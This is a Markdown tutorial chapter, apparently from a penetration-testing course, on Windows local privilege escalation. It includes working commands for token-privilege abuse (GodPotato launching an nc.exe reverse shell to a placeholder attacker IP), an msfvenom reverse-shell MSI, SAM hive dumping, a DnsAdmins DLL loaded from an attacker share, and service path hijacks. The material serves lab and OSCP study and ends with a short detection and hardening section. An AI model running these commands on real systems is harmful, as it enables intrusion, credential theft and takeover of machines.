---
title: "Windows Privilege Escalation"
description: "Complete Windows local privilege escalation playbook: situational awareness, dangerous user privileges (SeImpersonate, SeDebug, SeBackup, SeTakeOwnership), built-in groups, vulnerable services, weak permissions, UAC bypass, DLL hijacking, and kernel exploits."
chapter: 5
phase: "Privilege Escalation"
difficulty: "intermediate"
order: 5
tags: ["windows", "privesc", "seimpersonate", "services", "uac", "groups", "dll-hijacking"]
relatedLinks:
  - label: "DLL Hijacking: Three Variants with ProcMon"
    href: "/blog/dll-hijacking/"
  - label: "Windows Processes vs Programs"
    href: "/blog/processes-vs-programs/"
---

## Mental Model

Windows privilege escalation is rarely about a flashy kernel zero-day. It is almost always about **abusing identity delegation, misconfigured permissions, or trusted execution contexts** to move from a low-privileged user token to `NT AUTHORITY\SYSTEM` (or a higher-privileged service/admin account).

---

## 1. Situational Awareness & Initial Enumeration

Run these checks before reaching for automated tools:

```cmd
whoami /all
hostname && systeminfo
net users && net localgroup administrators
schtasks /query /fo LIST /v
wmic service get name,displayname,pathname,startmode | findstr /i "auto" | findstr /i /v "c:\windows\\"
netstat -ano
cmdkey /list
```

### Automated Enumeration Tools

- **WinPEAS (`winpeasx64.exe`)**: Comprehensive check of tokens, services, registry autoruns, creds, and unquoted paths.
- **PowerUp.ps1**: Classic PowerShell service/DLL/registry abuse checker (`Invoke-AllChecks`).
- **SharpUp.exe**: C# port of PowerUp suitable for in-memory execution.
- **Seatbelt.exe**: Host survey focused on situational awareness and defensive controls.
- **Watson / WES-NG**: Missing-patch kernel exploit correlation from `systeminfo` output.

---

## 2. Abusing Windows User Privileges (`whoami /priv`)

Check the **State** column—many tools automatically enable `Disabled` privileges assigned to your token via `AdjustTokenPrivileges`.

| Privilege | Impact | Primary Abuse Technique |
|---|---|---|
| **`SeImpersonatePrivilege` / `SeAssignPrimaryTokenPrivilege`** | Direct `SYSTEM` | Potato family (`GodPotato`, `PrintSpoofer`, `SweetPotato`, `RoguePotato`) |
| **`SeDebugPrivilege`** | Direct `SYSTEM` | Open `winlogon.exe` / `lsass.exe` to steal tokens or dump process memory |
| **`SeBackupPrivilege`** | Domain/Local Admin | Read any file ignoring DACLs (`reg save hklm\sam`, `diskshadow` + `robocopy /b` for `NTDS.dit`) |
| **`SeRestorePrivilege`** | Direct `SYSTEM` | Write/modify any file or registry key regardless of ACL |
| **`SeTakeOwnershipPrivilege`** | Direct `SYSTEM` | `takeown /f <file>` + `icacls <file> /grant %USERNAME%:F` on system binaries/services |
| **`SeLoadDriverPrivilege`** | Kernel / `SYSTEM` | Load vulnerable signed driver (e.g., `Capcom.sys`) and execute Ring 0 payload |

### Example: `SeImpersonatePrivilege` via GodPotato / PrintSpoofer

```cmd
# Modern Windows 10/11 & Server 2016–2022
GodPotato-NET4.exe -cmd "cmd /c whoami"
GodPotato-NET4.exe -cmd "C:\Temp\nc.exe <ATTACKER_IP> 4444 -e cmd.exe"

# PrintSpoofer (Server 2016/2019, Windows 10)
PrintSpoofer64.exe -i -c powershell.exe
```

### Example: `SeTakeOwnershipPrivilege`

```cmd
takeown /f "C:\Windows\System32\utilman.exe"
icacls "C:\Windows\System32\utilman.exe" /grant "%USERNAME%":F
copy C:\Windows\System32\cmd.exe C:\Windows\System32\utilman.exe
```

### Example: `SeBackupPrivilege` (Local SAM Extraction)

```cmd
reg save HKLM\SAM C:\Temp\sam.hive
reg save HKLM\SYSTEM C:\Temp\system.hive
reg save HKLM\SECURITY C:\Temp\security.hive
# Offline extraction on Kali:
# impacket-secretsdump -sam sam.hive -system system.hive -security security.hive LOCAL
```

---

## 3. Abusing Built-In Privileged Groups

| Group | Escalation Mechanism |
|---|---|
| **Backup Operators** | Carries `SeBackupPrivilege` & `SeRestorePrivilege` — dump `SAM`/`SYSTEM` or `NTDS.dit` via shadow copy |
| **Server Operators** | Can start/stop/reconfigure services on Domain Controllers (`sc config <svc> binPath= "..."`) |
| **Print Operators** | Has `SeLoadDriverPrivilege` — load vulnerable driver to elevate to Ring 0 |
| **DnsAdmins** | Can specify arbitrary DLL loaded by `dns.exe` (runs as `SYSTEM` on DC) via `dnscmd /config /serverlevelplugindll \\ip\share\evil.dll` |
| **Hyper-V Administrators** | Mount host drives or create VMs/hardlinks to overwrite protected OS files |
| **Event Log Readers** | Read `Security` / `PowerShell` logs (`wevtutil qe Security`) for accidentally logged plaintext passwords |

```cmd
# Server Operators: hijack existing service binary path
sc config VSS binPath= "cmd /c net localgroup administrators <USER> /add"
sc stop VSS && sc start VSS

# DnsAdmins: load plugin DLL as SYSTEM on Domain Controller
dnscmd.exe /config /serverlevelplugindll \\<ATTACKER_IP>\share\payload.dll
sc.exe stop dns && sc.exe start dns
```

---

## 4. Vulnerable Services & Weak Permissions

### A. Weak Service Permissions (`SERVICE_CHANGE_CONFIG`)

Check with `accesschk.exe` (Sysinternals) or PowerShell:

```cmd
accesschk.exe -uwcqv "Authenticated Users" * /accepteula
accesschk.exe -uwcqv "%USERNAME%" * /accepteula

# If modifiable:
sc config <SERVICE> binPath= "C:\Temp\shell.exe"
sc stop <SERVICE> && sc start <SERVICE>
```

### B. Unquoted Service Paths

If a service path contains spaces **and is not wrapped in quotes** (e.g., `C:\Program Files\App Folder\Service.exe`), Windows searches:
1. `C:\Program.exe`
2. `C:\Program Files\App.exe`
3. `C:\Program Files\App Folder\Service.exe`

If any intermediate directory is writable (`icacls "C:\Program Files\App Folder"`), drop your binary at the matching path and restart the service.

### C. Weak File / Folder Permissions on Service Binaries or `PATH`

If a `SYSTEM` service loads a binary or DLL from a writable directory, replace the binary or perform **DLL search-order hijacking** (see the dedicated [DLL Hijacking deep dive](/blog/dll-hijacking/)).

### D. Registry Autoruns & `AlwaysInstallElevated`

```cmd
reg query HKLM\SOFTWARE\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated
reg query HKCU\SOFTWARE\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated
```

If **both** return `0x1`, any user can install an arbitrary `.msi` package as `SYSTEM`:

```bash
# Generate MSI payload on attacker machine
msfvenom -p windows/x64/shell_reverse_tcp LHOST=<IP> LPORT=4444 -f msi -o priv.msi
# On target:
msiexec /quiet /qn /i C:\Temp\priv.msi
```

---

## 5. User Account Control (UAC) Bypass

When an account belongs to `Administrators` with a filtered medium-integrity token (`whoami /groups` shows `Medium Mandatory Level`), UAC protects the high-integrity token. Common auto-elevating bypasses (for lab/authorized assessments) target `fodhelper.exe`, `eventvwr.exe`, or `computerdefaults.exe` via `HKCU\Software\Classes\ms-settings\Shell\Open\command` hijacking.

> **OPSEC:** Registry-based `fodhelper` UAC bypasses are heavily signatured by Defender/EDR. Always test in an isolated VM and revert registry keys immediately.

---

## 6. Named Pipes, Processes & Kernel Exploits

- **Inter-Process Communication (IPC) & Named Pipes**: Enumerate pipes (`[System.IO.Directory]::GetFiles("\\.\pipe\")`) for weak ACLs allowing command injection into privileged services.
- **Credential Pillaging**: Check `Unattend.xml`, `sysprep.inf`, PowerShell `ConsoleHost_history.txt` (`(Get-PSReadlineOption).HistorySavePath`), IIS `web.config`, PuTTY/WinSCP sessions, and Sticky Notes SQLite DBs (full credential hunting covered in **Chapter 06**).
- **Kernel Exploits**: Treat kernel exploits (e.g., PrintNightmare, EternalBlue, legacy Win7/Server 2008 R2 CVEs) as a **last resort**—failed exploitation causes BSODs and service outages.

---

## 7. Defensive Detection & Hardening

- Monitor **Event ID 7045** (New Service Installed) and **Event ID 4697** (Service Installed in System) for anomalous `binPath` values or `cmd.exe` launchers.
- Alert on `SeLoadDriverPrivilege` / `SeDebugPrivilege` usage by non-administrative binaries.
- Audit service ACLs, unquoted paths, and `DnsAdmins` / `Server Operators` / `Backup Operators` memberships regularly.
- Keep `AlwaysInstallElevated` disabled (`0x0`) and set UAC to **Always Notify**.

---

## 8. HTB / THM / OSCP Windows PrivEsc Exam Checklist

1. Run `whoami /all` — check **every** privilege (`SeImpersonate`, `SeBackup`, `SeDebug`, `SeTakeOwnership`, `SeLoadDriver`) and group (`DnsAdmins`, `Server Operators`, `Backup Operators`, `Hyper-V Admins`).
2. Check **PowerShell history** (`ConsoleHost_history.txt`), `cmdkey /list`, `Unattend.xml`, and `HKLM\...\Winlogon` AutoLogon creds (see [Sauna](/labs/sauna/)).
3. Inspect non-Microsoft services (`wmic service get ...`), unquoted paths, and writable folders on `PATH`.
4. Check `AlwaysInstallElevated` in both `HKLM` and `HKCU`.
5. Run `WinPEASx64.exe` and `SharpUp.exe`, then verify **listening localhost ports** (`netstat -ano`) for internal web/DB admin consoles you can forward via Chisel/Ligolo-ng.
6. Check `systeminfo` patches against **WES-NG** only if permission/credential paths are exhausted.

---

## Next Step

For Unix/Linux hosts and containers, continue to **Chapter 06: Linux Privilege Escalation**.
